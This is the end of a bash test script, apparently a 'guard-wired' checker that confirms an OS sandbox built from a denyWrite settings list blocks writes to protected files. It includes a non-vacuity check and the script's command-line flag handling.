    _h0=$(_se_hash "$_f"); echo '# x' >> "$_f" 2>/dev/null || true
    [ "$_h0" != "$(_se_hash "$_f")" ] || { echo "FAIL: [leg 2] a plain write with no sandbox did not change ${_f#"$_se_base"/}"; _bad=1; }
  done
  if [ "$_bad" -eq 0 ]; then echo "PASS: [leg 2] the same plain writes with no sandbox change every protected file"; else rc=1; fi
  # Non-vacuity of the translation: with denyWrite emptied, the same plain writes DO land under the runtime.
  _se_cfg "$_se_settings" "$_se_repo" "$_se_home" "$_se_base/broken.json" nodeny
  _l1=0; _se_leg1 "$_se_base/broken.json" broken landed || _l1=$?
  [ "$_l1" -ne 3 ] || { _se_gap; return $?; }
  if [ "$_l1" -eq 0 ]; then echo "PASS: [non-vacuity] with denyWrite emptied the plain writes land, so leg 1 is graded"; else rc=1; fi
  [ "$rc" -eq 0 ] && echo "guard-wired --sandbox-enforce: OK (the default merged with the overlay template is enforced by the OS for the protected paths)"
  [ "$rc" -eq 0 ] || echo "guard-wired --sandbox-enforce: FAIL" >&2
  return "$rc"
}

mode=full
proj_dir="."
enforce=0
bonly=0
_GW_E2E=0   # set only by the flag below, never read from the environment (FLAG-NOT-ENV): the declaration seam of _gw_lb_since
while [ $# -gt 0 ]; do
  case "$1" in
    --selftest) selftest; exit $? ;;
    --selftest-e2e) _GW_E2E=1 ;;
    --rung1-only) mode=rung1only ;;
    --sandbox-enforce) enforce=1 ;;
    --boundary-only) bonly=1 ;;
    *) proj_dir="$1" ;;
  esac
  shift
done
[ "$_GW_E2E" -ne 1 ] || echo "NOTE: guard-wired test seams live — not a report on this machine"   # MUT-GWBANNER: a seam run says so, as doctor-boundary.sh does
if [ "$enforce" -eq 1 ]; then sandbox_enforce "$proj_dir"; exit $?; fi
if [ "$bonly" -eq 1 ]; then
  if _gw_boundary_only "$proj_dir"; then exit 0; else exit $?; fi
fi
check_dir "$proj_dir" "$mode"
exit $?
